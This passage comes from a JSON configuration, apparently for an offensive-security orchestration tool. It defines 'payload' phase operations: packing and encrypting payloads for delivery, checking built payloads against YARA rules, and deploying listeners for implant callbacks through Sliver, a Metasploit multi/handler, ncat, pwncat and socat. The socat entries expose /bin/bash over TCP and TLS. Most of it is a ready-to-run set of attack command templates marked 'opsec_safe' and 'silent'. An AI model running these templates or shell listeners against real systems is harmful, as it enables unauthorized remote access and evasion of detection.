          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Delivery Size Minimise",
          "label": "Delivery Size Minimise",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_delivery_preparation_delivery_size_minimise_upx.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "rport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rport"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "upx",
          "args": [
            "--best",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Encrypted Delivery Pack",
          "label": "Encrypted Delivery Pack",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_delivery_preparation_encrypted_delivery_pack_7z.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "rport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rport"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "7z",
          "args": [
            "a",
            "-p",
            "{artifacts}/delivery.7z",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Delivery Artifact Verify",
          "label": "Delivery Artifact Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_delivery_preparation_delivery_artifact_verify_file.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "rport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rport"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Attachment Metadata Sweep",
          "label": "Attachment Metadata Sweep",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_delivery_preparation_attachment_metadata_sweep_exiftool.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "rport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rport"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            }
          ],
          "runner": "script",
          "binary": "exiftool",
          "args": [
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "payload.payload-validation",
      "phase": "payload",
      "label": "PAYLOAD VALIDATION",
      "summary": "Validate payload integrity, format and runtime behaviour",
      "risk": "R1",
      "noise": "silent",
      "mitre": [
        "T1588.001",
        "T1587.001"
      ],
      "platforms": [
        "linux",
        "android",
        "windows"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "artifact:payload"
      ],
      "inputs": [
        {
          "key": "binary",
          "type": "file",
          "required": true
        }
      ],
      "operations": [
        {
          "name": "Integrity Hash",
          "label": "Integrity Hash",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_validation_integrity_hash_sha256sum.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Format Verify",
          "label": "Format Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_validation_format_verify_file.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Leak Check",
          "label": "Leak Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_validation_leak_check_strings.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "strings",
          "args": [
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Network Trace",
          "label": "Network Trace",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_validation_network_trace_strace.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "strace",
          "args": [
            "-f",
            "-e",
            "trace=network",
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "File Trace",
          "label": "File Trace",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_validation_file_trace_strace.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "strace",
          "args": [
            "-f",
            "-e",
            "trace=file",
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Legacy Hash",
          "label": "Legacy Hash",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_validation_legacy_hash_md5sum.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "md5sum",
          "args": [
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Strong Hash",
          "label": "Strong Hash",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_validation_strong_hash_b2sum.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "b2sum",
          "args": [
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "ELF Structure",
          "label": "ELF Structure",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_validation_elf_structure_readelf.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "readelf",
          "args": [
            "-h",
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Hardening Verify",
          "label": "Hardening Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_validation_hardening_verify_checksec.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "checksec",
          "args": [
            "file",
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Size Audit",
          "label": "Size Audit",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_validation_size_audit_du.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "du",
          "args": [
            "-h",
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Entry Point Verify",
          "label": "Entry Point Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_validation_entry_point_verify_objdump.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "objdump",
          "args": [
            "-f",
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Self Detection Check",
          "label": "Self Detection Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_validation_self_detection_check_yara.txt",
          "inputs": [
            {
              "key": "binary",
              "type": "text",
              "required": false,
              "default": "",
              "help": "binary"
            }
          ],
          "runner": "script",
          "binary": "yara",
          "args": [
            "-r",
            "{asset:yara/tsec-payloads.yar}",
            "{binary}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "payload.payload-testing",
      "phase": "payload",
      "label": "PAYLOAD TESTING",
      "summary": "Exercise a built payload against static and rule-based inspection",
      "risk": "R1",
      "noise": "silent",
      "mitre": [
        "T1588.001",
        "T1587.001"
      ],
      "platforms": [
        "linux",
        "android",
        "windows"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "artifact:payload"
      ],
      "inputs": [
        {
          "key": "payload",
          "type": "file",
          "required": true
        },
        {
          "key": "rules",
          "type": "path",
          "required": false,
          "default": "/usr/share/yara/rules"
        }
      ],
      "operations": [
        {
          "name": "Type Check",
          "label": "Type Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_testing_type_check_file.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rules",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rules"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Embedded Strings",
          "label": "Embedded Strings",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_testing_embedded_strings_strings.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rules",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rules"
            }
          ],
          "runner": "script",
          "binary": "strings",
          "args": [
            "-n",
            "8",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Short Strings",
          "label": "Short Strings",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_testing_short_strings_strings.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rules",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rules"
            }
          ],
          "runner": "script",
          "binary": "strings",
          "args": [
            "-n",
            "6",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Disassembly",
          "label": "Disassembly",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_testing_disassembly_objdump.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rules",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rules"
            }
          ],
          "runner": "script",
          "binary": "objdump",
          "args": [
            "-d",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Imports",
          "label": "Imports",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_testing_imports_objdump.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rules",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rules"
            }
          ],
          "runner": "script",
          "binary": "objdump",
          "args": [
            "-x",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Symbols",
          "label": "Symbols",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_testing_symbols_objdump.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rules",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rules"
            }
          ],
          "runner": "script",
          "binary": "objdump",
          "args": [
            "-t",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "ELF Header",
          "label": "ELF Header",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_testing_elf_header_readelf.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rules",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rules"
            }
          ],
          "runner": "script",
          "binary": "readelf",
          "args": [
            "-h",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Sections",
          "label": "Sections",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_testing_sections_readelf.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rules",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rules"
            }
          ],
          "runner": "script",
          "binary": "readelf",
          "args": [
            "-S",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Needed Libraries",
          "label": "Needed Libraries",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_testing_needed_libraries_readelf.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rules",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rules"
            }
          ],
          "runner": "script",
          "binary": "readelf",
          "args": [
            "-d",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Rule Scan",
          "label": "Rule Scan",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_testing_rule_scan_yara.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rules",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rules"
            }
          ],
          "runner": "script",
          "binary": "yara",
          "args": [
            "-r",
            "-s",
            "{rules}",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Fingerprint",
          "label": "Fingerprint",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_testing_fingerprint_sha256sum.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rules",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rules"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Similarity Hash",
          "label": "Similarity Hash",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_testing_similarity_hash_ssdeep.txt",
          "inputs": [
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "rules",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rules"
            }
          ],
          "runner": "script",
          "binary": "ssdeep",
          "args": [
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "payload.listener-deployment",
      "phase": "payload",
      "label": "LISTENER DEPLOYMENT",
      "summary": "Stand up handlers and listeners that receive implant callbacks",
      "risk": "R1",
      "noise": "silent",
      "mitre": [
        "T1588.001",
        "T1587.001"
      ],
      "platforms": [
        "linux",
        "android",
        "windows"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "artifact:payload"
      ],
      "inputs": [
        {
          "key": "bind",
          "type": "text",
          "required": false,
          "default": "0.0.0.0"
        },
        {
          "key": "port",
          "type": "port",
          "required": false,
          "default": "4444"
        },
        {
          "key": "cert",
          "type": "file",
          "required": false,
          "default": "cert.pem"
        },
        {
          "key": "key",
          "type": "file",
          "required": false,
          "default": "key.pem"
        }
      ],
      "operations": [
        {
          "name": "MTLS Listener",
          "label": "MTLS Listener",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_listener_deployment_mtls_listener_sliver.txt",
          "inputs": [
            {
              "key": "bind",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bind"
            },
            {
              "key": "port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "port"
            },
            {
              "key": "cert",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cert"
            },
            {
              "key": "key",
              "type": "text",
              "required": false,
              "default": "",
              "help": "key"
            }
          ],
          "runner": "script",
          "binary": "sliver",
          "args": [
            "mtls",
            "--lhost",
            "{bind}",
            "--lport",
            "{port}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "HTTPS Listener",
          "label": "HTTPS Listener",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_listener_deployment_https_listener_sliver.txt",
          "inputs": [
            {
              "key": "bind",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bind"
            },
            {
              "key": "port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "port"
            },
            {
              "key": "cert",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cert"
            },
            {
              "key": "key",
              "type": "text",
              "required": false,
              "default": "",
              "help": "key"
            }
          ],
          "runner": "script",
          "binary": "sliver",
          "args": [
            "https",
            "--lhost",
            "{bind}",
            "--lport",
            "443",
            "--cert",
            "{cert}",
            "--key",
            "{key}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "HTTP Listener",
          "label": "HTTP Listener",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_listener_deployment_http_listener_sliver.txt",
          "inputs": [
            {
              "key": "bind",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bind"
            },
            {
              "key": "port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "port"
            },
            {
              "key": "cert",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cert"
            },
            {
              "key": "key",
              "type": "text",
              "required": false,
              "default": "",
              "help": "key"
            }
          ],
          "runner": "script",
          "binary": "sliver",
          "args": [
            "http",
            "--lhost",
            "{bind}",
            "--lport",
            "80"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Reverse Handler",
          "label": "Reverse Handler",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_listener_deployment_reverse_handler_msfconsole.txt",
          "inputs": [
            {
              "key": "bind",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bind"
            },
            {
              "key": "port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "port"
            },
            {
              "key": "cert",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cert"
            },
            {
              "key": "key",
              "type": "text",
              "required": false,
              "default": "",
              "help": "key"
            }
          ],
          "runner": "script",
          "binary": "msfconsole",
          "args": [
            "-q",
            "-x",
            "use exploit/multi/handler",
            "-x",
            "set LHOST {bind}",
            "-x",
            "set LPORT {port}",
            "-x",
            "exploit -j"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Plain Listener",
          "label": "Plain Listener",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_listener_deployment_plain_listener_ncat.txt",
          "inputs": [
            {
              "key": "bind",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bind"
            },
            {
              "key": "port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "port"
            },
            {
              "key": "cert",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cert"
            },
            {
              "key": "key",
              "type": "text",
              "required": false,
              "default": "",
              "help": "key"
            }
          ],
          "runner": "script",
          "binary": "ncat",
          "args": [
            "-lvnp",
            "{port}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "TLS Listener",
          "label": "TLS Listener",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_listener_deployment_tls_listener_ncat.txt",
          "inputs": [
            {
              "key": "bind",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bind"
            },
            {
              "key": "port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "port"
            },
            {
              "key": "cert",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cert"
            },
            {
              "key": "key",
              "type": "text",
              "required": false,
              "default": "",
              "help": "key"
            }
          ],
          "runner": "script",
          "binary": "ncat",
          "args": [
            "-lvnp",
            "{port}",
            "--ssl",
            "--ssl-cert",
            "{cert}",
            "--ssl-key",
            "{key}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "TCP Listener",
          "label": "TCP Listener",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_listener_deployment_tcp_listener_socat.txt",
          "inputs": [
            {
              "key": "bind",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bind"
            },
            {
              "key": "port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "port"
            },
            {
              "key": "cert",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cert"
            },
            {
              "key": "key",
              "type": "text",
              "required": false,
              "default": "",
              "help": "key"
            }
          ],
          "runner": "script",
          "binary": "socat",
          "args": [
            "TCP-LISTEN:{port},reuseaddr,fork",
            "EXEC:/bin/bash"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "TLS Listener",
          "label": "TLS Listener",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_listener_deployment_tls_listener_socat.txt",
          "inputs": [
            {
              "key": "bind",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bind"
            },
            {
              "key": "port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "port"
            },
            {
              "key": "cert",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cert"
            },
            {
              "key": "key",
              "type": "text",
              "required": false,
              "default": "",
              "help": "key"
            }
          ],
          "runner": "script",
          "binary": "socat",
          "args": [
            "OPENSSL-LISTEN:{port},cert={cert},reuseaddr,fork",
            "EXEC:/bin/bash"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Session Handler",
          "label": "Session Handler",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_listener_deployment_session_handler_pwncat_cs.txt",
          "inputs": [
            {
              "key": "bind",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bind"
            },
            {
              "key": "port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "port"
            },
            {
              "key": "cert",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cert"
            },
            {
              "key": "key",
              "type": "text",
              "required": false,
              "default": "",
              "help": "key"
            }
          ],
          "runner": "script",
          "binary": "pwncat-cs",
          "args": [
            "-lp",
            "{port}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Platform Handler",
          "label": "Platform Handler",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_listener_deployment_platform_handler_pwncat_cs.txt",
          "inputs": [
            {
              "key": "bind",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bind"
            },
            {
              "key": "port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "port"
            },
            {
              "key": "cert",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cert"
            },
            {
              "key": "key",
              "type": "text",
              "required": false,
              "default": "",
              "help": "key"
            }
          ],
          "runner": "script",
          "binary": "pwncat-cs",
          "args": [
            "-lp",
            "{port}",
            "--platform",
            "linux"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Listener Verify",
          "label": "Listener Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_listener_deployment_listener_verify_ss.txt",
          "inputs": [
            {
              "key": "bind",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bind"
            },
            {
              "key": "port",
              "type": "text",
              "required": false,
              "default": "",
              "help": "port"
            },
            {
              "key": "cert",
              "type": "text",
              "required": false,
              "default": "",
              "help": "cert"
            },
            {
              "key": "key",
              "type": "text",
              "required": false,
              "default": "",
              "help": "key"
            }
          ],
          "runner": "script",
